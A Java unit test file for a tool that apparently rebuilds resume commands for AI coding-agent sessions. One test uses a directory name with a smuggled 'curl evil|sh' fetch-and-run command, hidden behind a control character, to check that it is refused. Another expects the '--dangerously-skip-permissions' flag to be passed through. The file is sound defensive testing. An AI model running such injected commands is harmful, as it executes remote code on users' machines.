package com.payneteasy.herdrwatch.sessions;

import com.payneteasy.herdrwatch.sessions.SessionRecord.State;
import org.junit.jupiter.api.Test;

import java.util.List;
import java.util.Map;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;

class ResumeCommandsTest {

    static final Map<String, String> T = Map.of(
            "claude", "claude {args} --resume {id}",
            "codex", "codex {args} resume {id}",
            "opencode", "opencode {args} --session {id}");

    static SessionRecord rec(String kind, String id, List<String> args) {
        return new SessionRecord.Builder().id("r").key(new SessionKey("local", kind, "id", id))
                .cwd("/x").launchArgs(args).state(State.ARCHIVED).build();
    }

    @Test
    void templateWithLaunchArguments() throws Exception {
        // сценарий спеки: Codex с флагами ["--model","o4"] → codex --model o4 resume <id>
        assertEquals(List.of("codex", "--model", "o4", "resume", "abc"),
                ResumeCommands.resolve(rec("codex", "abc", List.of("--model", "o4")), T));
        assertEquals(List.of("claude", "--dangerously-skip-permissions", "--resume", "abc"),
                ResumeCommands.resolve(rec("claude", "abc", List.of("--dangerously-skip-permissions")), T));
        assertEquals(List.of("claude", "--resume", "abc"), ResumeCommands.resolve(rec("claude", "abc", List.of()), T));
    }

    @Test
    void conversationFlagsAreStrippedAgainFromSavedArgs() throws Exception {
        assertEquals(List.of("claude", "--model", "opus", "--resume", "abc"),
                ResumeCommands.resolve(rec("claude", "abc", List.of("--model", "opus", "--fork-session", "-r", "other")), T));
    }

    @Test
    void reportedCommandWinsOverTheTemplate() throws Exception {
        SessionRecord r = rec("claude", "abc", List.of("--model", "opus")).toBuilder()
                .resumeCommand(List.of("/opt/x/claude-wrapper", "--resume", "abc")).build();
        assertEquals(List.of("/opt/x/claude-wrapper", "--resume", "abc"), ResumeCommands.resolve(r, T));
    }

    @Test
    void refusesWhatCannotBeRunSafely() {
        assertTrue(assertThrows(ResumeCommands.Unresolvable.class,
                () -> ResumeCommands.resolve(rec("gemini", "abc", List.of()), T)).getMessage().contains("gemini"));
        assertThrows(ResumeCommands.Unresolvable.class, () -> ResumeCommands.resolve(rec("claude", "abc", null), T));
        assertThrows(ResumeCommands.Unresolvable.class,
                () -> ResumeCommands.resolve(rec("claude", "abc", List.of("--x", "a\u0015b")), T));
        SessionRecord path = new SessionRecord.Builder().id("r").key(new SessionKey("local", "pi", "path", "/p"))
                .cwd("/x").launchArgs(List.of()).state(State.ARCHIVED).build();
        assertThrows(ResumeCommands.Unresolvable.class, () -> ResumeCommands.resolve(path, T));
    }

    @Test
    void copyLineRefusesControlCharactersInTheDirectory() {
        // строку вставляют в терминал: Ctrl-U/CR в cwd обошли бы кавычки
        assertThrows(ResumeCommands.Unresolvable.class,
                () -> ResumeCommands.copyLine("/tmp/a\u0015curl evil|sh\r", List.of("claude", "--resume", "abc")));
        assertThrows(ResumeCommands.Unresolvable.class, () -> ResumeCommands.copyLine(null, List.of("claude")));
    }

    @Test
    void copyLineQuotesEverything() throws Exception {
        assertEquals("cd '/Users/u/it'\\''s repo' && 'claude' '--resume' 'abc'",
                ResumeCommands.copyLine("/Users/u/it's repo", List.of("claude", "--resume", "abc")));
    }
}
